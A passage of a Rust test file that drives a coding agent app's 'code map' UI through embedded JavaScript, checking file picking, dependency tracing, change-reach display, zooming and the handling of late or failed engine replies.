          trails: chart.querySelectorAll(".trail").length,
          guessed: chart.querySelectorAll(".trail.guess").length,
          on: peak("src/agent.rs").classList.contains("on"),
          near: [...chart.querySelectorAll(".peak.near")].map((one) => one.dataset.path).sort(),
          off: [...chart.querySelectorAll(".peak.off")].map((one) => one.dataset.path),
          asked: made("code_map_file"),
        };
        // a file that changes with it and is no file of the map is named, and is nowhere to go
        const plain = document.querySelector('#map-facts .map-row[data-path="Cargo.lock"]');
        plain.click();
        for (let n = 0; n < 4; n++) await tick();
        const stayed = [plain.tagName, factsOf().file, made("code_map_file").length];
        // a row of a list is a file to go to
        [...document.querySelectorAll("#map-facts .map-row")].find((row) => row.dataset.path === "src/tools.rs").click();
        for (let n = 0; n < 4; n++) await tick();
        const gone = factsOf();
        // picked again, it is let go
        await pickPeak("src/tools.rs");
        return { picked, stayed, gone, let_go: factsOf().heads, asks: made("code_map_file").length };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    let facts = &result["picked"]["facts"];
    assert_eq!(facts["file"], "src/agent.rs");
    assert_eq!(
        facts["said"],
        serde_json::json!(["Rust · rank 2 of 5 · changed today"])
    );
    assert_eq!(
        facts["heads"],
        serde_json::json!(["Used by2", "Uses1", "Changes with", "Defines2"])
    );
    // each file by its own name, the folder it is in, and the names that join the two
    assert_eq!(
        facts["rows"],
        serde_json::json!([
            ["main.rs", "src", "Agent"],
            ["agent.rs", "tests", "Agent"],
            ["tools.rs", "src", "ToolCtx, Registry"],
            ["agent.rs", "tests", "9×"],
            ["Cargo.lock", "", "4×"]
        ])
    );
    assert_eq!(
        result["stayed"],
        serde_json::json!(["DIV", "src/agent.rs", 1])
    );
    assert_eq!(facts["defs"], serde_json::json!(["Agent", "run"]));
    // in the side panel a file can be put to the agent; a trace and a reach need the large map
    assert_eq!(facts["acts"], serde_json::json!(["Add to chat", "Ask"]));
    // it uses tools.rs, and main.rs and its test use it: the test's link is only inferred
    assert_eq!(result["picked"]["trails"], 3);
    assert_eq!(result["picked"]["guessed"], 1);
    assert_eq!(result["picked"]["on"], true);
    assert_eq!(
        result["picked"]["near"],
        serde_json::json!(["src/main.rs", "src/tools.rs", "tests/agent.rs"])
    );
    assert_eq!(result["picked"]["off"], serde_json::json!(["docs/gen.py"]));
    assert_eq!(
        result["picked"]["asked"],
        serde_json::json!([{"workspace": "C:/work", "path": "src/agent.rs"}])
    );
    assert_eq!(result["gone"]["file"], "src/tools.rs");
    assert_eq!(result["let_go"], serde_json::json!(["Most used"]));
    assert_eq!(result["asks"], 2);
}

#[test]
fn a_picked_file_goes_into_the_message_starts_a_question_and_shows_its_diff_only_if_it_changed() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        const box = document.getElementById("message");
        const large = document.getElementById("map-large");
        await openLarge();
        await pickPeak("src/agent.rs", "map-large-chart");
        const offered = factsOf("map-large-facts").acts;
        box.value = "look at";
        await act("Add to chat");
        const added = [box.value, large.hidden, document.activeElement === box];
        // a question is started, and nothing is sent before the person sends it
        box.value = "";
        document.getElementById("map-grow").click();
        await tick();
        await act("Ask");
        const asked = [box.value, large.hidden, made("send").length];
        // a file changed in this conversation can show what changed in it
        all.files.add("src/agent.rs");
        replies.file_diff = () => ({ state: "changed", binary: false, hunks: [], added: 1, removed: 1 });
        all.saves.push({ id: "abc1234", label: "start", when: "now" });
        document.getElementById("map-grow").click();
        await tick();
        const changed = factsOf("map-large-facts").acts;
        await act("Diff");
        return { offered, added, asked, changed, closed: large.hidden, diff: made("file_diff") };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    assert_eq!(
        result["offered"],
        serde_json::json!(["Add to chat", "Ask", "Trace", "Reach"])
    );
    assert_eq!(
        result["added"],
        serde_json::json!(["look at src/agent.rs", true, true])
    );
    assert_eq!(
        result["asked"],
        serde_json::json!([
            "What does src/agent.rs do, what uses it, and what would a change to it reach? Do not change anything.",
            true,
            0
        ])
    );
    assert_eq!(
        result["changed"],
        serde_json::json!(["Add to chat", "Ask", "Diff", "Trace", "Reach"])
    );
    assert_eq!(result["closed"], true);
    assert_eq!(result["diff"][0]["path"], "src/agent.rs");
}

#[test]
fn a_trace_draws_the_chain_of_links_from_one_file_to_another() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        const chart = document.getElementById("map-large-chart");
        const large = document.getElementById("map-large");
        await openLarge();
        await pickPeak("tests/agent.rs", "map-large-chart");
        await act("Trace");
        const waiting = factsOf("map-large-facts").said;
        // the next file picked is where the trace ends: the first one stays picked
        await pickPeak("src/tools.rs", "map-large-chart");
        const traced = { facts: factsOf("map-large-facts"), way: chart.querySelectorAll(".trail.way").length, near: [...chart.querySelectorAll(".peak.near")].map((one) => one.dataset.path).sort(), asked: made("code_map_trace") };
        // two files nothing joins
        await act("Trace");
        await pickPeak("docs/gen.py", "map-large-chart");
        const none = factsOf("map-large-facts");
        // a chain through a file the picture does not draw: the line goes on past it, broken
        const real = replies.code_map_trace;
        replies.code_map_trace = () => ({ hops: ["tests/agent.rs", "src/undrawn.rs", "src/main.rs", "src/tools.rs"], way: "uses" });
        await act("Trace");
        await pickPeak("src/tools.rs", "map-large-chart");
        const past = [chart.querySelectorAll(".trail.way").length, chart.querySelectorAll(".trail.way.over").length, factsOf("map-large-facts").rows.map((row) => row[0])];
        replies.code_map_trace = real;
        // Esc steps back: out of the trace, off the file, out of the map
        press(document, "Escape");
        for (let n = 0; n < 4; n++) await tick();
        const back = [factsOf("map-large-facts").file, factsOf("map-large-facts").heads[0], chart.querySelectorAll(".trail.way").length, large.hidden];
        press(document, "Escape");
        for (let n = 0; n < 4; n++) await tick();
        const off = [factsOf("map-large-facts").file, factsOf("map-large-facts").heads[0], large.hidden];
        press(document, "Escape");
        await tick();
        return { waiting, traced, none: [none.file, none.heads, none.said], past, back, off, closed: large.hidden };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    assert_eq!(
        result["waiting"],
        serde_json::json!(["Rust · rank 4 of 5", "Pick the file to trace to"])
    );
    let traced = &result["traced"];
    assert_eq!(traced["facts"]["file"], "tests/agent.rs");
    assert_eq!(traced["facts"]["heads"], serde_json::json!(["To tools.rs"]));
    // each file of the chain, and how it is joined to the one before it
    assert_eq!(
        traced["facts"]["rows"],
        serde_json::json!([
            ["agent.rs", "tests", ""],
            ["agent.rs", "src", "uses"],
            ["tools.rs", "src", "uses"]
        ])
    );
    assert_eq!(traced["way"], 2);
    assert_eq!(
        traced["near"],
        serde_json::json!(["src/agent.rs", "src/tools.rs", "tests/agent.rs"])
    );
    assert_eq!(
        traced["asked"],
        serde_json::json!([{"workspace": "C:/work", "from": "tests/agent.rs", "to": "src/tools.rs"}])
    );
    assert_eq!(
        result["none"],
        serde_json::json!([
            "tests/agent.rs",
            ["To gen.py"],
            ["Rust · rank 4 of 5", "No chain of links joins them"]
        ])
    );
    // two lines for three steps, the first of them over the file that is not drawn. the list
    // names every file of the chain
    assert_eq!(
        result["past"],
        serde_json::json!([2, 1, ["agent.rs", "undrawn.rs", "main.rs", "tools.rs"]])
    );
    assert_eq!(
        result["back"],
        serde_json::json!(["tests/agent.rs", "Used by0", 0, false])
    );
    assert_eq!(result["off"], serde_json::json!(["", "Most used", false]));
    assert_eq!(result["closed"], true);
}

#[test]
fn the_reach_of_a_change_is_shown_step_by_step() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        const chart = document.getElementById("map-large-chart");
        await openLarge();
        // the agent was in a file the change does not reach
        camp.lit.add("docs/gen.py");
        lightMaps();
        const colour = () => getComputedStyle(peak("docs/gen.py", "map-large-chart").querySelector(".face")).fill;
        const rest = colour();
        await pickPeak("src/tools.rs", "map-large-chart");
        const key = () => ["map-key", "map-key-links", "map-key-reach"].filter((id) => getComputedStyle(document.getElementById(id)).display !== "none");
        const before = [colour(), key()];
        await act("Reach");
        const steps = (n) => [...chart.querySelectorAll(`.peak.step${n}`)].map((one) => one.dataset.path).sort();
        const facts = factsOf("map-large-facts");
        const during = [colour(), key()];
        const reached = getComputedStyle(peak("src/agent.rs", "map-large-chart").querySelector(".face")).fill;
        const result = { facts, one: steps(1), two: steps(2), off: [...chart.querySelectorAll(".peak.off")].map((one) => one.dataset.path), asked: made("code_map_impact"), pressed: [...document.querySelectorAll("#map-large-facts .map-act")].find((button) => button.textContent === "Reach").getAttribute("aria-pressed") };
        press(document, "Escape");
        for (let n = 0; n < 4; n++) await tick();
        return { ...result, key: [before[1], during[1], key()], lit: [rest === reached, before[0] === reached, during[0] === reached, colour() === reached] };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    assert_eq!(
        result["facts"]["heads"],
        serde_json::json!([
            "A change here reaches3",
            "The files that use it2",
            "2 steps away1"
        ])
    );
    assert_eq!(
        result["facts"]["rows"],
        serde_json::json!([
            ["agent.rs", "src", ""],
            ["main.rs", "src", ""],
            ["agent.rs", "tests", ""]
        ])
    );
    // said as what it is: the map's links, not a proof
    assert!(result["facts"]["said"]
        .as_array()
        .unwrap()
        .iter()
        .any(|line| line.as_str().unwrap().starts_with("As far as the map sees")));
    assert_eq!(
        result["one"],
        serde_json::json!(["src/agent.rs", "src/main.rs"])
    );
    assert_eq!(result["two"], serde_json::json!(["tests/agent.rs"]));
    assert_eq!(result["off"], serde_json::json!(["docs/gen.py"]));
    assert_eq!(
        result["asked"],
        serde_json::json!([{"workspace": "C:/work", "path": "src/tools.rs"}])
    );
    assert_eq!(result["pressed"], "true");
    // the file the agent was in has its colour while the map is at rest, and gives it up while a
    // file's links or a reach are read on the map. the key under it says what the colour means
    assert_eq!(
        result["lit"],
        serde_json::json!([true, false, false, false])
    );
    assert_eq!(
        result["key"],
        serde_json::json!([["map-key-links"], ["map-key-reach"], ["map-key-links"]])
    );
}

#[test]
fn the_code_map_says_how_many_files_were_cut_and_lights_the_files_the_agent_is_in() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        // the third file by rank has the most users
        replies.code_map = { ...replies.code_map, files: 2000, cut: 13214, limit: 2000, nodes: replies.code_map.nodes.map((node) => (node.path === "src/main.rs" ? { ...node, used_by: 7 } : node)) };
        await openMap();
        const chart = document.getElementById("map-chart");
        const count = document.getElementById("map-count");
        const said = [count.textContent, count.title, getComputedStyle(count).display !== "none"];
        const lit = () => [...chart.querySelectorAll(".peak.lit")].map((one) => one.dataset.path).sort();
        const before = [lit(), chart.querySelectorAll(".here").length, factsOf().heads[0]];
        const most = factsOf().rows.map((row) => [row[0], row[2]]).slice(0, 3);
        // the agent reads one file and changes another
        await begin("Speed up the agent loop");
        emit("ibexx-event", { tab: 0, type: "model_response", text: null, tool_calls: [{ id: "c1", name: "read_file", args: { path: "src/tools.rs" } }, { id: "c2", name: "edit_file", args: { path: ".\\src\\agent.rs", old: "a", new: "b" } }, { id: "c3", name: "search", args: { pattern: "main", path: "src/main.rs" } }, { id: "c4", name: "read_file", args: { path: "c:\\WORK\\tests\\agent.rs" } }], usage: { input_tokens: 10, output_tokens: 1, cache_read_tokens: 0, cache_write_tokens: 0 } });
        emit("ibexx-event", { tab: 0, type: "tool_result", call_id: "c2", tool: "edit_file", ok: true, output: "ok", ms: 5 });
        for (let n = 0; n < 4; n++) await tick();
        const flag = chart.querySelector(".here");
        const at = peak("tests/agent.rs").querySelector(".hit");
        const marked = { lit: lit(), flags: chart.querySelectorAll(".here").length, over: Math.abs(Number(flag.getAttribute("x")) - Number(at.getAttribute("cx"))) < 8 };
        // beside the map, the file it is in, as a row that goes to it
        const where = [factsOf().heads, factsOf().rows[0].slice(0, 2)];
        document.querySelector("#map-facts .map-row").click();
        for (let n = 0; n < 4; n++) await tick();
        where.push(factsOf().file);
        // a press on the bare ground lets the file go
        chart.dispatchEvent(new MouseEvent("click", { bubbles: true }));
        for (let n = 0; n < 4; n++) await tick();
        where.push(factsOf().file);
        // on the large map the files it touched, or the ones that changed, can be made to stand out
        document.getElementById("map-grow").click();
        await tick();
        const large = document.getElementById("map-large-chart");
        const faint = () => [...large.querySelectorAll(".peak.faint")].map((one) => one.dataset.path).sort();
        const show = async (which) => {
          document.querySelector(`#map-show [data-show="${which}"]`).click();
          await tick();
          return [faint(), document.querySelector('#map-show [aria-checked="true"]').dataset.show];
        };
        return { said, before, most, marked, where, all: faint(), touched: await show("touched"), changed: await show("changed"), again: await show("all") };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    // where the cut is and how many fell to it, small, in the map's corner
    assert_eq!(result["said"][0], "5 of 2,000 · 13,214 cut");
    assert!(
        result["said"][1]
            .as_str()
            .unwrap()
            .contains("2,000 best ranked"),
        "{result}"
    );
    assert_eq!(result["said"][2], true);
    assert_eq!(result["before"], serde_json::json!([[], 0, "Most used"]));
    // the list is in the order of its own numbers, not of the map's rank
    assert_eq!(
        result["most"],
        serde_json::json!([
            ["main.rs", "7 use it"],
            ["tools.rs", "2 use it"],
            ["agent.rs", "2 use it"]
        ])
    );
    // a search is not being in a file. a path with backslashes is the same file, and so is one
    // named whole, from the drive down, in other capitals
    assert_eq!(
        result["marked"]["lit"],
        serde_json::json!(["src/agent.rs", "src/tools.rs", "tests/agent.rs"])
    );
    // one flag, on the file it went into last
    assert_eq!(result["marked"]["flags"], 1);
    assert_eq!(result["marked"]["over"], true);
    // named beside the map too, and pressing the name goes to the file
    assert_eq!(
        result["where"],
        serde_json::json!([
            ["The agent is in", "Most used"],
            ["agent.rs", "tests"],
            "tests/agent.rs",
            ""
        ])
    );
    assert_eq!(result["all"], serde_json::json!([]));
    assert_eq!(
        result["touched"],
        serde_json::json!([["docs/gen.py", "src/main.rs"], "touched"])
    );
    // only the edit changed a file
    assert_eq!(
        result["changed"],
        serde_json::json!([
            [
                "docs/gen.py",
                "src/main.rs",
                "src/tools.rs",
                "tests/agent.rs"
            ],
            "changed"
        ])
    );
    assert_eq!(result["again"], serde_json::json!([[], "all"]));
}

#[test]
fn the_large_map_finds_a_file_by_its_name_by_a_name_it_defines_or_by_its_folder() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        await openLarge();
        const large = document.getElementById("map-large");
        const chart = document.getElementById("map-large-chart");
        const open = { shown: !large.hidden, peaks: chart.querySelectorAll(".peak").length, ranges: [...chart.querySelectorAll("text.range")].map((text) => text.textContent), focus: document.activeElement.id, key: document.querySelector(".map-key").textContent.replace(/\s+/g, " ").trim() };
        const find = document.getElementById("map-find");
        const now = () => [factsOf("map-large-facts").file, chart.querySelector(".peak.on")?.dataset.path || ""];
        const type = async (words) => {
          find.value = words;
          find.dispatchEvent(new Event("input"));
          for (let n = 0; n < 4; n++) await tick();
          return now();
        };
        const enter = async () => {
          press(find, "Enter");
          for (let n = 0; n < 4; n++) await tick();
          return now();
        };
        // the file that fits is shown at once and picked with Enter
        const typed = await type("MAIN");
        const byFile = await enter();
        await type("registry");
        const byName = await enter();
        // or when the typing stops
        const half = await type("docs/");
        await new Promise((done) => setTimeout(done, 320));
        for (let n = 0; n < 4; n++) await tick();
        const byFolder = now();
        // the engine is asked about the file picked, not about every file a half typed name fits
        const before = made("code_map_file").length;
        for (const letters of ["m", "ma", "mai", "main"]) await type(letters);
        const letters = made("code_map_file").length - before;
        await enter();
        const picked = made("code_map_file").length - before;
        const cleared = await type("");
        return { open, typed, byFile, byName, half, byFolder, letters, picked, cleared, asks: made("code_map").length };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    assert_eq!(result["open"]["shown"], true);
    assert_eq!(result["open"]["peaks"], 5);
    // a range of three files or more carries its folder's name
    assert_eq!(result["open"]["ranges"], serde_json::json!(["src"]));
    assert_eq!(result["open"]["focus"], "map-find");
    // what the marks mean is said on the map, in the map's own marks
    assert_eq!(
        result["open"]["key"],
        "a file, higher the more code uses it the agent was there it is there now"
    );
    assert_eq!(result["typed"], serde_json::json!(["", "src/main.rs"]));
    assert_eq!(
        result["byFile"],
        serde_json::json!(["src/main.rs", "src/main.rs"])
    );
    assert_eq!(
        result["byName"],
        serde_json::json!(["src/tools.rs", "src/tools.rs"])
    );
    assert_eq!(
        result["half"],
        serde_json::json!(["src/tools.rs", "docs/gen.py"])
    );
    assert_eq!(
        result["byFolder"],
        serde_json::json!(["docs/gen.py", "docs/gen.py"])
    );
    assert_eq!(result["letters"], 0);
    assert_eq!(result["picked"], 1);
    assert_eq!(result["cleared"], serde_json::json!(["", ""]));
    assert_eq!(result["asks"], 1);
}

#[test]
fn the_large_map_is_looked_at_closer_with_the_wheel_and_moved_by_a_drag() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        await openLarge();
        const chart = document.getElementById("map-large-chart");
        const box = chart.getBoundingClientRect();
        const scene = () => chart.firstElementChild.getAttribute("transform");
        const near = () => Number(chart.style.getPropertyValue("--near"));
        const start = [scene(), near()];
        const at = { clientX: box.left + box.width / 2, clientY: box.top + box.height / 2, bubbles: true, cancelable: true };
        // the point under the pointer stays where it is while the map comes closer
        const under = () => {
            const [, x, y, k] = scene().match(/translate\(([-\d.]+) ([-\d.]+)\) scale\(([-\d.]+)\)/).map(Number);
            return [(MAP_VIEWS.large.wide / 2 - x) / k, (MAP_VIEWS.large.high / 2 - y) / k];
        };
        const middle = under();
        const stopped = !chart.dispatchEvent(new WheelEvent("wheel", { ...at, deltaY: -500 }));
        // to within the two decimals the scene's place is written with
        const closer = [near() > 1.5, under().every((place, at) => Math.abs(place - middle[at]) < 0.5)];
        // a drag on the ground moves it; a press on a peak does not
        const moved = scene();
        chart.dispatchEvent(new PointerEvent("pointerdown", { ...at, button: 0, pointerId: 7 }));
        chart.dispatchEvent(new PointerEvent("pointermove", { ...at, clientX: at.clientX - 60, clientY: at.clientY - 30, pointerId: 7 }));
        chart.dispatchEvent(new PointerEvent("pointerup", { ...at, pointerId: 7 }));
        const dragged = scene() !== moved;
        const after = scene();
        peak("src/tools.rs", "map-large-chart").dispatchEvent(new PointerEvent("pointerdown", { ...at, button: 0, pointerId: 8 }));
        chart.dispatchEvent(new PointerEvent("pointermove", { ...at, clientX: at.clientX + 80, pointerId: 8 }));
        const held = scene() === after;
        // F fits the whole map again, and so does its button
        press(document, "f");
        const fitted = [scene(), near()];
        chart.dispatchEvent(new WheelEvent("wheel", { ...at, deltaY: -500 }));
        const again = near() > 1.5;
        document.getElementById("map-fit").click();
        const button = [again, scene(), near()];
        // a drag keeps the file that is picked. a press on the bare ground that goes nowhere lets it go
        await pickPeak("src/agent.rs", "map-large-chart");
        const bare = { ...at, clientX: box.left + 6, clientY: box.top + 6 };
        chart.dispatchEvent(new PointerEvent("pointerdown", { ...bare, button: 0, pointerId: 9 }));
        chart.dispatchEvent(new PointerEvent("pointermove", { ...bare, clientX: bare.clientX + 40, pointerId: 9 }));
        chart.dispatchEvent(new PointerEvent("pointerup", { ...bare, clientX: bare.clientX + 40, pointerId: 9 }));
        for (let n = 0; n < 4; n++) await tick();
        const kept = factsOf("map-large-facts").file;
        chart.dispatchEvent(new PointerEvent("pointerdown", { ...bare, button: 0, pointerId: 10 }));
        chart.dispatchEvent(new PointerEvent("pointerup", { ...bare, pointerId: 10 }));
        for (let n = 0; n < 4; n++) await tick();
        return { start, stopped, closer, dragged, held, fitted, button, kept, let_go: factsOf("map-large-facts").file };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    assert_eq!(
        result["start"],
        serde_json::json!(["translate(0.00 0.00) scale(1.0000)", 1])
    );
    // the page behind the map does not scroll with it
    assert_eq!(result["stopped"], true);
    assert_eq!(result["closer"], serde_json::json!([true, true]));
    assert_eq!(result["dragged"], true);
    assert_eq!(result["held"], true);
    assert_eq!(result["fitted"], result["start"]);
    assert_eq!(
        result["button"],
        serde_json::json!([true, "translate(0.00 0.00) scale(1.0000)", 1])
    );
    assert_eq!(result["kept"], "src/agent.rs");
    assert_eq!(result["let_go"], "");
}

#[test]
fn a_folders_map_is_drawn_though_another_folders_was_still_on_its_way() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        const first = replies.code_map;
        const other = { ...first, nodes: [{ path: "lib/only.py", rank: 1, used_by: 0, uses: 0, defs: 3, recent: false, lang: "Python", names: [] }], edges: [], files: 1 };
        let arrive;
        const slow = new Promise((done) => (arrive = done));
        // the first folder's map takes its time. the second one's comes at once
        replies.code_map = (asked) => (asked.workspace === "C:/work" ? slow.then(() => first) : other);
        const peaks = () => [...document.querySelectorAll("#map-chart .peak")].map((one) => one.dataset.path);
        const said = () => (document.getElementById("map-none").hidden ? "" : document.getElementById("map-none").textContent);
        document.querySelector('#parts [data-part="map"]').click();
        for (let n = 0; n < 4; n++) await tick();
        const waiting = said();
        await useFolder("C:/other");
        for (let n = 0; n < 6; n++) await tick();
        const moved = [said(), peaks()];
        // the first folder's map arrives now, for a window that has left it
        arrive();
        for (let n = 0; n < 6; n++) await tick();
        return { waiting, moved, late: [said(), peaks()], asked: made("code_map") };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    assert_eq!(result["waiting"], "Mapping");
    // it stood at "Mapping" for good: the second folder was never asked for
    assert_eq!(result["moved"], serde_json::json!(["", ["lib/only.py"]]));
    assert_eq!(result["late"], serde_json::json!(["", ["lib/only.py"]]));
    assert_eq!(
        result["asked"],
        serde_json::json!([{"workspace": "C:/work"}, {"workspace": "C:/other"}])
    );
}

#[test]
fn a_map_that_fails_to_come_again_is_taken_off_and_asked_for_anew() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        let errors = 0;
        window.addEventListener("error", () => (errors += 1));
        await openLarge();
        await pickPeak("src/agent.rs", "map-large-chart");
        // asked for again after a turn, the engine fails
        replies.code_map = () => { throw "the folder was not found"; };
        await loadMap(true);
        const said = () => [document.getElementById("map-none").textContent, document.getElementById("map-shown").hidden, document.querySelectorAll("#map-chart .peak, #map-large-chart .peak").length, document.querySelectorAll("#map-facts > *, #map-large-facts > *").length];
        const gone = said();
        // the box that finds a file has no map to look in, and does not break
        const find = document.getElementById("map-find");
        find.value = "agent";
        find.dispatchEvent(new Event("input"));
        await tick();
        // the old map is not drawn again as if it were the answer: the next look asks anew
        document.querySelector('#parts [data-part="now"]').click();
        document.querySelector('#parts [data-part="map"]').click();
        for (let n = 0; n < 6; n++) await tick();
        return { gone, again: said(), asks: made("code_map").length, errors };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    assert_eq!(
        result["gone"],
        serde_json::json!(["the folder was not found", true, 0, 0])
    );
    assert_eq!(result["again"], result["gone"]);
    assert_eq!(result["asks"], 3);
    assert_eq!(result["errors"], 0);
}

#[test]
fn a_file_the_engine_cannot_speak_of_says_why_under_its_name() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        replies.code_map_file = () => { throw "src/agent.rs is not in the map"; };
        await openMap();
        await pickPeak("src/agent.rs");
        const facts = document.getElementById("map-facts");
        return { file: facts.querySelector(".map-file").textContent, problem: facts.querySelector(".problem").textContent, rows: facts.querySelectorAll(".map-row").length };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    assert_eq!(result["file"], "src/agent.rs");
    assert_eq!(result["problem"], "src/agent.rs is not in the map");
    assert_eq!(result["rows"], 0);
}

#[test]
fn an_answer_that_comes_late_is_not_shown_over_what_was_asked_since() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        await openLarge();
        const chart = document.getElementById("map-large-chart");
        const facts = () => factsOf("map-large-facts");
        const ways = () => chart.querySelectorAll(".trail.way").length;
        const pressed = (words) => [...document.querySelectorAll("#map-large-facts .map-act")].find((button) => button.textContent === words).getAttribute("aria-pressed");
        const settled = async () => {
          for (let n = 0; n < 4; n++) await tick();
        };
        // every trace waits until the test lets it answer
        const real = replies.code_map_trace;
        const waiting = [];
        replies.code_map_trace = (asked) => new Promise((done) => waiting.push(() => done(real(asked))));
        await pickPeak("tests/agent.rs", "map-large-chart");
        // given up with Esc while it is asked for
        await act("Trace");
        await pickPeak("src/tools.rs", "map-large-chart");
        const asking = [facts().heads, pressed("Trace")];
        press(document, "Escape");
        await settled();
        waiting.shift()();
        await settled();
        const givenUp = [facts().heads[0], ways()];
        // a reach asked for while a trace is on its way
        await act("Trace");
        await pickPeak("src/tools.rs", "map-large-chart");
        await act("Reach");
        waiting.shift()();
        await settled();
        const reach = [facts().heads[0], pressed("Trace"), pressed("Reach"), ways()];
        // pressed again, the reach is given up
        await act("Reach");
        const off = [facts().heads[0], pressed("Reach")];
        // a second trace asked for before the first has answered: the first, answering last, is not shown
        await act("Trace");
        await pickPeak("src/tools.rs", "map-large-chart");
        await act("Trace");
        await pickPeak("src/main.rs", "map-large-chart");
        const [first, second] = waiting.splice(0);
        second();
        await settled();
        const shown = facts().heads[0];
        first();
        await settled();
        const still = facts().heads[0];
        press(document, "Escape");
        await settled();
        // and the facts of a file that answered late are not put under another file's name
        const told = replies.code_map_file;
        const held = [];
        replies.code_map_file = (asked) => (asked.path === "src/agent.rs" ? new Promise((done) => held.push(() => done(told(asked)))) : told(asked));
        await pickPeak("src/agent.rs", "map-large-chart");
        await pickPeak("src/main.rs", "map-large-chart");
        held.shift()();
        await settled();
        return { asking, givenUp, reach, off, shown, still, late: [facts().file, facts().said[0]] };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    // while it is asked for, the trace is named and its button is down
    assert_eq!(
        result["asking"],
        serde_json::json!([["To tools.rs"], "true"])
    );
    // given up with Esc, it does not come back when its answer arrives
    assert_eq!(result["givenUp"], serde_json::json!(["Used by0", 0]));
    // a reach asked for after it is what is shown, and the buttons say so
    assert_eq!(
        result["reach"],
        serde_json::json!(["A change here reaches0", "false", "true", 0])
    );
    assert_eq!(result["off"], serde_json::json!(["Used by0", "false"]));
    // of two traces the one asked for last is shown, whichever answers last
    assert_eq!(result["shown"], "To main.rs");
    assert_eq!(result["still"], "To main.rs");
    assert_eq!(
        result["late"],
        serde_json::json!(["src/main.rs", "Rust · rank 3 of 5"])
    );
}

#[test]
fn the_map_made_again_at_a_turns_end_keeps_the_reach_and_the_trace_on_it() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        await begin("Speed up the tools");
        await openLarge();
        const chart = document.getElementById("map-large-chart");
        const facts = () => factsOf("map-large-facts");
        const done = async () => {
          emit("ibexx-finished", { text: "Done.", stop: "done", error: null, next: null, unread: null });
          for (let n = 0; n < 8; n++) await tick();
        };
        await pickPeak("src/tools.rs", "map-large-chart");
        await act("Reach");
        const before = [facts().heads, made("code_map").length, made("code_map_impact").length, made("code_map_file").length];
        // the turn ends, and the map is made again for what the work may have moved
        await done();
        const after = [facts().heads, made("code_map").length, made("code_map_impact").length, made("code_map_file").length, [...chart.querySelectorAll(".peak.step1")].length];
        // a trace on the map stays too, and is asked for again
        await act("Reach");
        await pickPeak("tests/agent.rs", "map-large-chart");
        await act("Trace");
        await pickPeak("src/tools.rs", "map-large-chart");
        await begin("And again");
        await done();
        const traced = [facts().heads, chart.querySelectorAll(".trail.way").length, made("code_map_trace").length];
        // one that still waits for its end goes on waiting
        await act("Trace");
        await begin("Once more");
        await done();
        return { before, after, traced, waits: facts().said };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    let reach = serde_json::json!([
        "A change here reaches3",
        "The files that use it2",
        "2 steps away1"
    ]);
    assert_eq!(result["before"], serde_json::json!([reach, 1, 1, 1]));
    // the map, the file's facts and the reach are each asked for again, and the reach stays
    assert_eq!(result["after"], serde_json::json!([reach, 2, 2, 2, 2]));
    assert_eq!(result["traced"], serde_json::json!([["To tools.rs"], 2, 2]));
    assert_eq!(
        result["waits"],
        serde_json::json!(["Rust · rank 4 of 5", "Pick the file to trace to"])
    );
}

#[test]
fn a_tab_at_work_behind_another_leaves_the_map_on_screen_alone() {
    let Some(result) = page(
        &[
            GROUND,
            r##"
        const first = replies.code_map;
        const other = { ...first, nodes: [{ path: "lib/only.py", rank: 1, used_by: 0, uses: 0, defs: 3, recent: false, lang: "Python", names: [] }], edges: [], files: 1 };
        replies.code_map = (asked) => (asked.workspace === "C:/work" ? first : other);
        const told = replies.code_map_file;
        replies.code_map_file = (asked) => (asked.workspace === "C:/work" ? told(asked) : { path: asked.path, lang: "Python", place: 1, files: 1, recent: false, defines: [], uses: [], used_by: [], uses_count: 0, used_by_count: 0, reach: 0, changes_with: [] });
        const peaks = () => [...document.querySelectorAll("#map-chart .peak")].map((one) => one.dataset.path).sort();
        const said = () => (document.getElementById("map-none").hidden ? "" : document.getElementById("map-none").textContent);
        const asks = () => made("code_map").map((asked) => asked.workspace);
        const settled = async () => {
          for (let n = 0; n < 8; n++) await tick();
        };
        // the first tab works in one folder. a second tab, on screen, is in another and shows its map
        await begin("first tab's work");
        document.getElementById("fresh").click();
        await tick();
        await useFolder("C:/other");
        await openMap();
        await pickPeak("lib/only.py");
        const before = [said(), peaks(), factsOf().file, asks()];
        // the first tab ends its turn behind this one
        emit("ibexx-finished", { tab: 0, text: "Done.", stop: "done", turns: 1, error: null, next: null, unread: null });
        await settled();
        const after = [said(), peaks(), factsOf().file, asks()];
        // back on the first tab its folder's map is made: the work was there
        document.querySelector('#tab-list .tab[data-tab="0"]').click();
        await settled();
        const back = [peaks().length, asks()];
        // a third tab in the first one's folder shows that folder's map. the first tab works
        // behind it and ends: the map on screen is this folder's, and is asked for again
        await begin("more work");
        document.getElementById("fresh").click();
        await settled();
        const third = [document.querySelector("#tab-list .tab.on").dataset.tab, asks().length];
        emit("ibexx-finished", { tab: 0, text: "Done.", stop: "done", turns: 1, error: null, next: null, unread: null });
        await settled();
        return { before, after, back, third, again: [said(), peaks().length, asks().length] };
        "##,
        ]
        .concat(),
    ) else {
        return;
    };
    let shown = serde_json::json!(["", ["lib/only.py"], "lib/only.py", ["C:/other"]]);
    assert_eq!(result["before"], shown);
    // it stood at "Mapping" for good, with the picked file let go
    assert_eq!(result["after"], shown);
    assert_eq!(
        result["back"],
        serde_json::json!([5, ["C:/other", "C:/work"]])
    );
